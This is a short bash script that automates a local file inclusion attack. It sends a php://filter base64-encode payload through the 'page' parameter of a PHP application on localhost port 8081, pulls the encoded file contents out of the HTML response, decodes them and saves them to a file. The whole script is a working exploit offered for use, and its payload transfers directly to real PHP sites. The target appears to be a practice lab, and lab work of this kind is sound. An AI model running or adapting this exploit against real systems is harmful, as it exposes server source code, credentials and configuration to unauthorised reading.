#!/usr/bin/env bash

greenColour="\e[0;32m\033[1m"
endColour="\033[0m\e[0m"
redColour="\e[0;31m\033[1m"
blueColour="\e[0;34m\033[1m"
yellowColour="\e[0;33m\033[1m"
purpleColour="\e[0;35m\033[1m"
turquoiseColour="\e[0;36m\033[1m"
grayColour="\e[0;37m\033[1m"

trap ctrl_c SIGINT

function ctrl_c(){
  echo -e "\n\t${redColour}[!] Exiting...${endColour}"
  exit 1
}

function help_pannel(){
    echo -e "\n\t${turquoiseColour}-------------------- Help Pannel --------------------${endColour}"
    echo -e "\n\t\t${yellowColour}[+] -t: Write the resource to include${endColour}"
    echo -e "\t\t${yellowColour}[+] -f: Write the file to send the data${endColour}"
    echo -e "\t\t${yellowColour}[+] -h: Prints this help pannel${endColour}"
}

function apply_filter(){
  resource="$1"
  files="$2"
  main_url="http://127.0.0.1:8081/index.php?page=php://filter/convert.base64-encode/resource="
  if [[ -n "$1" ]]; then
    echo -e "\n\t${turquoiseColour}-------------------- Starting Attack --------------------${endColour}"
    request=$(curl -s -X GET "${main_url}${resource}" | grep '<main class="">' -A 1 | xargs | awk '{print $3}')
    if [[ "${request}" ]]; then
      echo -e "\n\t\t${greenColour}[+] Extracted Data:${endColour}"
      echo "${request}"
      echo -e "\n\t\t${yellowColour}[+] Decoded Data:${endColour}"
      echo "$(echo -n ${request} | base64 -d)"
      echo -e "\n\t\t${blueColour}[+] Sended to file ${files}${endColour}"
      echo -e "${request}\n\n$(echo -n ${request} | base64 -d)" > ${files}
    else
      echo -e "\n\t${redColour}[!] File not found${endColour}"
    fi
  else
    echo -e "\n\t${redColour}[!] Write a resource to include${endColour}"
  fi
}

declare -i counter=0

while getopts "t:f:h" arg; do

  case $arg in
    t) target=$OPTARG; let counter+=2;;
    f) sfile=$OPTARG; let counter+=2;;
    h);;
  esac

done

if [[ $counter -eq 4 ]]; then
  apply_filter $target $sfile
else
  help_pannel
fi
